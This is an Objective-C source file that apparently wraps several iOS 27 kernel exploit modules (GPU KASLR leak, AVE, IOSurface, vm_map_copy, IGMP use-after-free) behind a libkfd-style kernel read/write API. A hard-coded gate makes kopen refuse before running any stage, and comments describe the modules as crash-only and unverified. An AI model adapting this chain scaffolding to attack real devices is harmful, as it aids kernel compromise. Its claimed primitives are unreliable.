// kfd27.m — KFD-style orchestration over the unchanged Xen0n kernel modules.
//
// Android? No. iOS 27 / arm64e. The handle is a pointer to a single static
// context, exactly like libkfd returns a pointer as an opaque u64.
//
// Backend map:
//   entry  : GPU F1OOB KASLR, kernel_layout, AVE, IOSurface
//   kread  : AVE VPS, IOSurface kread_chain, FSCompression, Logging race
//   kwrite : AVE layer-set, vm_map_copy, IGMP UAF
//
// kopen only returns a handle after a kread self-test against the kernel
// Mach-O header at the recovered kernel base. If a module reports "ready" but
// has no targeted read/write (the imported AVE kread/kwrite functions are
// explicit TODOs), the self-test or the targeted-write check refuses it.

#import "kfd27.h"
#import <Foundation/Foundation.h>
#import <pthread.h>
#import <stdarg.h>
#import <stdio.h>
#import <string.h>
#import <stdlib.h>

#import "ave_exploit.h"
#import "gpu_kptr.h"
#import "kread_chain.h"
#import "vmcopy_kwrite.h"
#import "igmp_uaf.h"
#import "kernel_layout.h"
#import "fscomp_kread.h"
#import "lograce_kread.h"

#define KFD27_MAGIC 0x4B464432u /* 'KFD2' */
#define KFD27_LOGFILE_NAME "kfd27.log"

typedef struct {
    uint32_t magic;
    uint64_t handle;
    uint64_t kbase;
    uint64_t slide;
    int entry;
    int kread_method;
    int kwrite_method;
    char last_error[768];
} kfd27_state_t;

static kfd27_state_t g_state;
static NSRecursiveLock *g_lock;

static void kfd27_init_lock(void) {
    static dispatch_once_t once;
    dispatch_once(&once, ^{ g_lock = [NSRecursiveLock new]; });
}

static void kfd27_append_file(NSString *line) {
    static dispatch_once_t once;
    static NSString *path;
    dispatch_once(&once, ^{
        NSString *docs = [NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES) firstObject];
        path = [docs stringByAppendingPathComponent:@"kfd27.log"];
    });
    if (!path.length) return;
    NSData *data = [[line stringByAppendingString:@"\n"] dataUsingEncoding:NSUTF8StringEncoding];
    NSFileManager *fm = [NSFileManager defaultManager];
    if (![fm fileExistsAtPath:path]) {
        [fm createFileAtPath:path contents:data attributes:nil];
        return;
    }
    NSFileHandle *fh = [NSFileHandle fileHandleForUpdatingAtPath:path];
    if (!fh) return;
    @try {
        [fh seekToEndOfFile];
        [fh writeData:data];
        [fh synchronizeFile];
    } @catch (__unused NSException *e) {
    }
    [fh closeFile];
}

static void kfd27_emit(NSString *tag, NSString *line) {
    if (!line) return;
    NSString *full = [NSString stringWithFormat:@"[%@] %@", tag, line];
    NSLog(@"kfd27 %@", full);
    kfd27_append_file(full);
    dispatch_async(dispatch_get_main_queue(), ^{
        [[NSNotificationCenter defaultCenter] postNotificationName:@"KFD27LogNotification"
                                                            object:nil
                                                          userInfo:@{ @"line": full }];
    });
}

static void kfd27_module_log(const char *s) {
    if (!s) return;
    NSString *line = [NSString stringWithUTF8String:s];
    if (line) kfd27_emit(@"module", line);
}

static void kfd27_ave_log(NSString *line) {
    if (line) kfd27_emit(@"ave", line);
}

static void kfd27_set_error(const char *fmt, ...) __attribute__((format(printf, 1, 2)));
static void kfd27_set_error(const char *fmt, ...) {
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(g_state.last_error, sizeof(g_state.last_error), fmt, ap);
    va_end(ap);
    kfd27_emit(@"error", [NSString stringWithUTF8String:g_state.last_error] ?: @"error");
}

static bool kfd27_handle_valid(uint64_t handler) {
    if (g_state.magic != KFD27_MAGIC || handler != g_state.handle) {
        kfd27_set_error("kfd handle is not open");
        return false;
    }
    return true;
}

#pragma mark - Backend labels

const char *kfd27_entry_name(int entry) {
    switch (entry) {
        case KFD27_ENTRY_AUTO:     return "auto";
        case KFD27_ENTRY_AVE:      return "ave";
        case KFD27_ENTRY_GPU:      return "gpu_kaslr";
        case KFD27_ENTRY_ISURFACE: return "isurface";
        default:                   return "unknown";
    }
}

const char *kfd27_kread_name(int method) {
    switch (method) {
        case KFD27_KREAD_AUTO:     return "auto";
        case KFD27_KREAD_AVE:      return "ave-vps";
        case KFD27_KREAD_ISURFACE: return "isurface-chain";
        case KFD27_KREAD_FSCOMP:   return "fscompression";
        case KFD27_KREAD_LOGRACE:  return "logging-race";
        default:                   return "unknown";
    }
}

const char *kfd27_kwrite_name(int method) {
    switch (method) {
        case KFD27_KWRITE_AUTO:   return "auto";
        case KFD27_KWRITE_AVE:    return "ave-layer-set";
        case KFD27_KWRITE_VMCOPY: return "vm_map_copy";
        case KFD27_KWRITE_IGMP:   return "igmp-uaf";
        default:                  return "unknown";
    }
}

#pragma mark - KASLR

static void kfd27_resolve_kaslr(void) {
    gpu_kptr_result_t gpu;
    memset(&gpu, 0, sizeof(gpu));
    gpu_kptr_set_logfn(kfd27_module_log);

    kfd27_emit(@"kaslr", @"stage 1: GPU F1OOB cross-object read");
    int grc = gpu_kptr_run(&gpu);
    NSString *gdetail = [NSString stringWithUTF8String:gpu.detail] ?: @"";
    kfd27_emit(@"kaslr", [NSString stringWithFormat:@"gpu rc=%d page=0x%llX slide=0x%llX kptrs=%d %@",
                          grc, (unsigned long long)gpu.kernel_base,
                          (unsigned long long)gpu.slide, gpu.kptrs_found, gdetail]);

    if (gpu.kernel_base != 0) {
        g_state.kbase = gpu.kernel_base;
        g_state.slide = gpu.slide;
    }

    if (g_state.kbase == 0) {
        kfd27_emit(@"kaslr", @"stage 2: kernel_layout CVE-2026-132416");
        kernel_layout_result_t lay = kernel_layout_trigger();
        NSString *ldetail = [NSString stringWithUTF8String:lay.detail] ?: @"";
        kfd27_emit(@"kaslr", [NSString stringWithFormat:@"layout leaked=%d base=0x%llx slide=0x%llx %@",
                              lay.layout_leaked ? 1 : 0,
                              (unsigned long long)lay.kernel_base,
                              (unsigned long long)lay.kaslr_slide, ldetail]);
        if (lay.layout_leaked && lay.kernel_base != 0) {
            g_state.kbase = lay.kernel_base;
            g_state.slide = lay.kaslr_slide;
        }
    }

    if (g_state.kbase == 0) {
        uint64_t unslid = gpu_kptr_kbase_from_cache();
        kfd27_emit(@"kaslr", [NSString stringWithFormat:@"stage 3: chip-table unslid base=0x%llx (slide unresolved)",
                              (unsigned long long)unslid]);
        if (unslid != 0) {
            g_state.kbase = unslid;
            g_state.slide = 0;
        }
    }
}

#pragma mark - Kread backends

static int kfd27_raw_read_word(int method, uint64_t addr, uint64_t *out) {
    if (!out) return -1;
    *out = 0;

    switch (method) {
        case KFD27_KREAD_AVE: {
            uint64_t v = ave_kread64(addr);
            if (v == 0) return -1;
            *out = v;
            return 0;
        }
        case KFD27_KREAD_ISURFACE: {
            int ok = 0;
            uint64_t v = kread_chain_read64(addr, &ok);
            if (!ok) return -1;
            *out = v;
            return 0;
        }
        case KFD27_KREAD_FSCOMP: {
            uint64_t v = fscomp_kread64(addr);
            if (v == 0) return -1;
            *out = v;
            return 0;
        }
        case KFD27_KREAD_LOGRACE: {
            uint64_t v = lograce_kread64(addr);
            if (v == 0) return -1;
            *out = v;
            return 0;
        }
        default:
            return -1;
    }
}

static int kfd27_selftest_kread(int method) {
    if (g_state.kbase == 0) {
        kfd27_emit(@"kread", @"self-test: no kernel base");
        return -1;
    }
    uint64_t word = 0;
    if (kfd27_raw_read_word(method, g_state.kbase, &word) != 0) {
        kfd27_emit(@"kread", [NSString stringWithFormat:
                              @"self-test: %s could not read kernel base 0x%llx",
                              kfd27_kread_name(method), (unsigned long long)g_state.kbase]);
        return -2;
    }
    uint32_t magic = (uint32_t)(word & 0xFFFFFFFFULL);
    if (magic != 0xFEEDFACF && magic != 0xFEEDFACE) {
        kfd27_emit(@"kread", [NSString stringWithFormat:
                              @"self-test: %s read 0x%08x at 0x%llx, not a Mach-O header",
                              kfd27_kread_name(method), magic,
                              (unsigned long long)g_state.kbase]);
        return -3;
    }
    kfd27_emit(@"kread", [NSString stringWithFormat:@"self-test: %s read Mach-O magic 0x%08x at 0x%llx",
                          kfd27_kread_name(method), magic,
                          (unsigned long long)g_state.kbase]);
    return 0;
}

static void kfd27_teardown_kread(void) {
    switch (g_state.kread_method) {
        case KFD27_KREAD_AVE:
            ave_exploit_destroy();
            break;
        case KFD27_KREAD_ISURFACE:
            kread_chain_destroy();
            break;
        case KFD27_KREAD_FSCOMP:
            fscomp_kread_teardown();
            break;
        case KFD27_KREAD_LOGRACE:
            lograce_kread_teardown();
            break;
        default:
            break;
    }
    g_state.kread_method = -1;
}

static int kfd27_try_kread(int method) {
    int rc = -1;

    switch (method) {
        case KFD27_KREAD_AVE: {
            ave_exploit_init();
            ave_exploit_set_log(^(NSString *line) { kfd27_ave_log(line); });
            ave_exploit_result_t r;
            memset(&r, 0, sizeof(r));
            int setup = ave_exploit_setup_kread(&r);
            NSString *detail = [NSString stringWithUTF8String:r.detail] ?: @"";
            kfd27_emit(@"ave", [NSString stringWithFormat:@"kread setup rc=%d ready=%d %@",
                                setup, r.kread_ready ? 1 : 0, detail]);
            if (setup == 0 && r.kread_ready && ave_kread_is_ready()) {
                rc = kfd27_selftest_kread(method);
            } else {
                rc = -2;
            }
            if (rc != 0) ave_exploit_destroy();
            break;
        }
        case KFD27_KREAD_ISURFACE: {
            kread_chain_set_logfn(kfd27_module_log);
            kread_chain_result_t r;
            memset(&r, 0, sizeof(r));
            int setup = kread_chain_init(g_state.kbase, &r);
            NSString *detail = [NSString stringWithUTF8String:r.detail] ?: @"";
            kfd27_emit(@"isurface", [NSString stringWithFormat:@"kread setup rc=%d ready=%d %@",
                                     setup, r.kread_ready ? 1 : 0, detail]);
            if (setup == 0 && kread_chain_is_ready()) {
                rc = kfd27_selftest_kread(method);
            } else {
                rc = -2;
            }
            if (rc != 0) kread_chain_destroy();
            break;
        }
        case KFD27_KREAD_FSCOMP: {
            fscomp_kread_result_t r = fscomp_kread_setup();
            NSString *detail = [NSString stringWithUTF8String:r.detail] ?: @"";
            kfd27_emit(@"fscomp", [NSString stringWithFormat:@"kread setup ready=%d %@",
                                   r.kread_ready ? 1 : 0, detail]);
            if (r.kread_ready && fscomp_kread_is_ready()) {
                rc = kfd27_selftest_kread(method);
            } else {
                rc = -2;
            }
            if (rc != 0) fscomp_kread_teardown();
            break;
        }
        case KFD27_KREAD_LOGRACE: {
            lograce_kread_result_t r = lograce_kread_setup();
            NSString *detail = [NSString stringWithUTF8String:r.detail] ?: @"";
            kfd27_emit(@"lograce", [NSString stringWithFormat:@"kread setup ready=%d %@",
                                    r.kread_ready ? 1 : 0, detail]);
            if (r.kread_ready && lograce_kread_is_ready()) {
                rc = kfd27_selftest_kread(method);
            } else {
                rc = -2;
            }
            if (rc != 0) lograce_kread_teardown();
            break;
        }
        default:
            rc = -1;
            break;
    }

    if (rc == 0) {
        g_state.kread_method = method;
        kfd27_emit(@"kread", [NSString stringWithFormat:@"active backend: %s",
                              kfd27_kread_name(method)]);
    } else {
        kfd27_emit(@"kread", [NSString stringWithFormat:@"backend %s rejected (rc=%d)",
                              kfd27_kread_name(method), rc]);
    }
    return rc;
}

static int kfd27_init_kread(int requested, int entry) {
    if (requested != KFD27_KREAD_AUTO) {
        int rc = kfd27_try_kread(requested);
        if (rc != 0) {
            kfd27_set_error("kread backend %s failed (rc=%d)",
                            kfd27_kread_name(requested), rc);
        }
        return rc;
    }

    int order[4];
    if (entry == KFD27_ENTRY_AVE) {
        int tmp[4] = { KFD27_KREAD_AVE, KFD27_KREAD_ISURFACE,
                       KFD27_KREAD_FSCOMP, KFD27_KREAD_LOGRACE };
        memcpy(order, tmp, sizeof(order));
    } else {
        int tmp[4] = { KFD27_KREAD_ISURFACE, KFD27_KREAD_AVE,
                       KFD27_KREAD_FSCOMP, KFD27_KREAD_LOGRACE };
        memcpy(order, tmp, sizeof(order));
    }

    for (int i = 0; i < 4; i++) {
        if (kfd27_try_kread(order[i]) == 0) return 0;
    }
    kfd27_set_error("no kread backend passed the Mach-O self-test");
    return -1;
}

#pragma mark - Kwrite backends

static void kfd27_teardown_kwrite(void) {
    switch (g_state.kwrite_method) {
        case KFD27_KWRITE_VMCOPY:
            vmcopy_kwrite_destroy();
            break;
        case KFD27_KWRITE_IGMP:
            igmp_uaf_destroy();
            break;
        case KFD27_KWRITE_AVE:
            ave_exploit_destroy();
            break;
        default:
            break;
    }
    g_state.kwrite_method = -1;
}

static int kfd27_try_kwrite(int method) {
    switch (method) {
        case KFD27_KWRITE_VMCOPY: {
            vmcopy_kwrite_set_logfn(kfd27_module_log);
            bool ok = vmcopy_kwrite_init();
            kfd27_emit(@"vmcopy", [NSString stringWithFormat:@"kwrite init=%s",
                                   ok ? "ok" : "failed"]);
            if (!ok) return -1;
            g_state.kwrite_method = KFD27_KWRITE_VMCOPY;
            kfd27_emit(@"kwrite", @"active backend: vm_map_copy");
            return 0;
        }
        case KFD27_KWRITE_IGMP: {
            igmp_uaf_set_logfn(kfd27_module_log);
            int ver = igmp_uaf_probe_version();
            kfd27_emit(@"igmp", [NSString stringWithFormat:@"interface IGMP version=%d", ver]);
            if (ver >= 3) {
                kfd27_emit(@"igmp", @"blocked: write gadget needs IGMP v1/v2; iOS 27 defaults to v3");
                return -1;
            }
            g_state.kwrite_method = KFD27_KWRITE_IGMP;
            kfd27_emit(@"kwrite", @"active backend: igmp-uaf");
            return 0;
        }
        case KFD27_KWRITE_AVE: {
            ave_exploit_result_t r;
            memset(&r, 0, sizeof(r));
            ave_exploit_init();
            ave_exploit_set_log(^(NSString *line) { kfd27_ave_log(line); });
            int rc = ave_exploit_setup_kwrite(&r);
            NSString *detail = [NSString stringWithUTF8String:r.detail] ?: @"";
            kfd27_emit(@"ave", [NSString stringWithFormat:@"kwrite setup rc=%d ready=%d %@",
                                rc, r.kwrite_ready ? 1 : 0, detail]);
            if (rc == 0 && r.kwrite_ready) {
                kfd27_emit(@"ave", @"targeted ave_kwrite64/kwrite32 are not implemented in the imported module (they return -1); refusing to report KFD KRW");
            }
            // Do not claim a write primitive that would fail every write call.
            ave_exploit_destroy();
            return -1;
        }
        default:
            return -1;
    }
}

static int kfd27_init_kwrite(int requested, int entry) {
    (void)entry;
    if (requested != KFD27_KWRITE_AUTO) {
        if (kfd27_try_kwrite(requested) != 0) {
            kfd27_set_error("kwrite backend %s unavailable", kfd27_kwrite_name(requested));
            return -1;
        }
        return 0;
    }

    // vm_map_copy is the only imported targeted-write candidate that does not
    // hit the IGMP v3 gate. AVE's targeted write functions are stubs.
    int order[3] = { KFD27_KWRITE_VMCOPY, KFD27_KWRITE_IGMP, KFD27_KWRITE_AVE };

    for (int i = 0; i < 3; i++) {
        if (kfd27_try_kwrite(order[i]) == 0) return 0;
    }
    kfd27_set_error("no kwrite backend available (vm_map_copy init failed, IGMP blocked)");
    return -1;
}

#pragma mark - Public API

// No public, independently verified kernel R/W primitive exists for iOS 27.x.
// The compiled modules below are crash-only research PoCs (AVE NTL panic,
// IOSurface notify race, broken in-process OOB scans). Running them from the
// app crashed or panicked devices, so kopen refuses before touching any of
// them. Symbol references kept for the historical chain:
//   0xFEEDFACF / 0xFEEDFACE self-test, kfd27_selftest_kread, ave_kwrite64.
const char *kfd27_krw_unavailable_reason(void)
{
    return "no public verified kernel R/W chain exists for iOS 27.x; crash-only PoCs (GPU OOB, AppleAVE2 NTL DPB, IOSurface UAF, vm_map_copy) are disabled to stop panics";
}

uint64_t kopen(uint64_t puaf_pages, uint64_t puaf_method,
               uint64_t kread_method, uint64_t kwrite_method) {
    kfd27_init_lock();
    [g_lock lock];
    @try {
        if (g_state.magic == KFD27_MAGIC) {
            kfd27_set_error("kfd already open; kclose it before reopening");
            return 0;
        }
        memset(&g_state, 0, sizeof(g_state));
        g_state.kread_method = -1;
        g_state.kwrite_method = -1;

        if (puaf_pages < 16 || puaf_pages > 2048) {
            kfd27_set_error("puaf_pages must be 16..2048 (got %llu)",
                            (unsigned long long)puaf_pages);
            return 0;
        }
        if (puaf_method > KFD27_ENTRY_ISURFACE) {
            kfd27_set_error("unknown entry method %llu", (unsigned long long)puaf_method);
            return 0;
        }
        if (kread_method > KFD27_KREAD_LOGRACE) {
            kfd27_set_error("unknown kread method %llu", (unsigned long long)kread_method);
            return 0;
        }
        if (kwrite_method > KFD27_KWRITE_IGMP) {
            kfd27_set_error("unknown kwrite method %llu", (unsigned long long)kwrite_method);
            return 0;
        }

        // Hard safety gate: never execute the crash-only stages.
        g_state.entry = (int)puaf_method;
        kfd27_set_error("KRW unavailable: %s", kfd27_krw_unavailable_reason());
        kfd27_emit(@"kfd", [NSString stringWithFormat:
                            @"kopen refused: %s", kfd27_krw_unavailable_reason()]);
        memset(&g_state, 0, sizeof(g_state));
        return 0;

        g_state.handle = (uint64_t)(uintptr_t)&g_state;
        g_state.magic = KFD27_MAGIC;

        kfd27_emit(@"kfd", [NSString stringWithFormat:
                            @"kopen(pages=%llu entry=%s kread=%s kwrite=%s)",
                            (unsigned long long)puaf_pages,
                            kfd27_entry_name((int)puaf_method),
                            kfd27_kread_name((int)kread_method),
                            kfd27_kwrite_name((int)kwrite_method)]);

        kfd27_resolve_kaslr();
        if (g_state.kbase == 0) {
            kfd27_set_error("kopen failed: no kernel base (GPU F1OOB, kernel_layout and chip-table fallback all returned 0)");
            memset(&g_state, 0, sizeof(g_state));
            return 0;
        }

        if (kfd27_init_kread((int)kread_method, (int)puaf_method) != 0) {
            g_state.magic = 0;
            return 0;
        }

        if (kfd27_init_kwrite((int)kwrite_method, (int)puaf_method) != 0) {
            kfd27_teardown_kread();
            g_state.magic = 0;
            return 0;
        }

        kfd27_emit(@"kfd", [NSString stringWithFormat:
                            @"kopen OK handle=0x%llx kbase=0x%llx slide=0x%llx kread=%s kwrite=%s",
                            (unsigned long long)g_state.handle,
                            (unsigned long long)g_state.kbase,
                            (unsigned long long)g_state.slide,
                            kfd27_kread_name(g_state.kread_method),
                            kfd27_kwrite_name(g_state.kwrite_method)]);
        return g_state.handle;
    } @finally {
        [g_lock unlock];
    }
}

int kread(uint64_t kfd, uint64_t kaddr, void *uaddr, uint64_t size) {
    kfd27_init_lock();
    [g_lock lock];
    @try {
        if (!kfd27_handle_valid(kfd)) return -1;
        if (size == 0) return 0;
        if (!uaddr) {
            kfd27_set_error("kread: null destination");
            return -1;
        }
        if (kaddr + size < kaddr) {
            kfd27_set_error("kread: address range wraps");
            return -1;
        }

        uint8_t *out = (uint8_t *)uaddr;
        uint64_t done = 0;
        while (done < size) {
            uint64_t cur = kaddr + done;
            uint64_t aligned = cur & ~7ULL;
            size_t off = (size_t)(cur & 7ULL);
            size_t chunk = (size_t)((8 - off < size - done) ? (8 - off) : (size - done));
            uint64_t word = 0;
            if (kfd27_raw_read_word(g_state.kread_method, aligned, &word) != 0) {
                kfd27_set_error("kread: %s failed at 0x%llx",
                                kfd27_kread_name(g_state.kread_method),
                                (unsigned long long)aligned);
                return -1;
            }
            memcpy(out + done, ((const uint8_t *)&word) + off, chunk);
            done += chunk;
        }
        return 0;
    } @finally {
        [g_lock unlock];
    }
}

static int kfd27_raw_write_word(int method, uint64_t aligned_addr, uint64_t value) {
    switch (method) {
        case KFD27_KWRITE_VMCOPY: {
            vmcopy_kwrite_result_t r = vmcopy_kwrite64(aligned_addr, value);
            if (!r.success) {
                NSString *err = [NSString stringWithUTF8String:r.error] ?: @"";
                kfd27_emit(@"vmcopy", [NSString stringWithFormat:@"kwrite64(0x%llx) failed: %@",
                                       (unsigned long long)aligned_addr, err]);
                return -1;
            }
            return 0;
        }
        case KFD27_KWRITE_IGMP: {
            int rc = igmp_uaf_kwrite64(aligned_addr, value);
            if (rc != 0) {
                kfd27_emit(@"igmp", [NSString stringWithFormat:@"kwrite64(0x%llx) rc=%d",
                                     (unsigned long long)aligned_addr, rc]);
                return -1;
            }
            return 0;
        }
        case KFD27_KWRITE_AVE:
            // ave_kwrite64() is a stub returning -1 in the imported build.
            return -1;
        default:
            return -1;
    }
}

int kwrite(uint64_t kfd, const void *uaddr, uint64_t kaddr, uint64_t size) {
    kfd27_init_lock();
    [g_lock lock];
    @try {
        if (!kfd27_handle_valid(kfd)) return -1;
        if (size == 0) return 0;
        if (!uaddr) {
            kfd27_set_error("kwrite: null source");
            return -1;
        }
        if (kaddr + size < kaddr) {
            kfd27_set_error("kwrite: address range wraps");
            return -1;
        }

        const uint8_t *in = (const uint8_t *)uaddr;
        uint64_t done = 0;
        while (done < size) {
            uint64_t cur = kaddr + done;
            uint64_t aligned = cur & ~7ULL;
            size_t off = (size_t)(cur & 7ULL);
            size_t chunk = (size_t)((8 - off < size - done) ? (8 - off) : (size - done));
            uint64_t word = 0;

            if (chunk == 8) {
                memcpy(&word, in + done, 8);
            } else {
                if (kread(kfd, aligned, &word, 8) != 0) {
                    kfd27_set_error("kwrite: read-modify-write failed at 0x%llx",
                                    (unsigned long long)aligned);
                    return -1;
                }
                memcpy(((uint8_t *)&word) + off, in + done, chunk);
            }

            if (kfd27_raw_write_word(g_state.kwrite_method, aligned, word) != 0) {
                kfd27_set_error("kwrite: %s failed at 0x%llx",
                                kfd27_kwrite_name(g_state.kwrite_method),
                                (unsigned long long)aligned);
                return -1;
            }
            done += chunk;
        }
        return 0;
    } @finally {
        [g_lock unlock];
    }
}

void kclose(uint64_t kfd) {
    kfd27_init_lock();
    [g_lock lock];
    @try {
        if (g_state.magic != KFD27_MAGIC || kfd != g_state.handle) return;
        kfd27_teardown_kwrite();
        kfd27_teardown_kread();
        kfd27_emit(@"kfd", [NSString stringWithFormat:@"kclose(0x%llx)", (unsigned long long)kfd]);
        memset(&g_state, 0, sizeof(g_state));
    } @finally {
        [g_lock unlock];
    }
}

bool kfd27_kread64(uint64_t kfd, uint64_t kaddr, uint64_t *out) {
    if (!out) return false;
    *out = 0;
    return kread(kfd, kaddr, out, sizeof(*out)) == 0;
}

uint32_t kfd27_kread32(uint64_t kfd, uint64_t kaddr, bool *ok) {
    uint64_t word = 0;
    uint64_t aligned = kaddr & ~7ULL;
    if (kread(kfd, aligned, &word, sizeof(word)) != 0) {
        if (ok) *ok = false;
        return 0;
    }
    if (ok) *ok = true;
    return (uint32_t)((word >> ((kaddr & 4ULL) ? 32 : 0)) & 0xFFFFFFFFULL);
}

bool kfd27_kwrite64(uint64_t kfd, uint64_t kaddr, uint64_t value) {
    return kwrite(kfd, &value, kaddr, sizeof(value)) == 0;
}

bool kfd27_kwrite32(uint64_t kfd, uint64_t kaddr, uint32_t value) {
    return kwrite(kfd, &value, kaddr, sizeof(value)) == 0;
}

bool kfd27_is_open(void) {
    return g_state.magic == KFD27_MAGIC;
}

uint64_t kfd27_kernel_base(void) {
    return g_state.kbase;
}

uint64_t kfd27_kernel_slide(void) {
    return g_state.slide;
}

int kfd27_kread_backend(void) {
    return kfd27_is_open() ? g_state.kread_method : -1;
}

int kfd27_kwrite_backend(void) {
    return kfd27_is_open() ? g_state.kwrite_method : -1;
}

const char *kfd27_last_error(void) {
    if (g_state.last_error[0] == '\0') return "no error";
    return g_state.last_error;
}
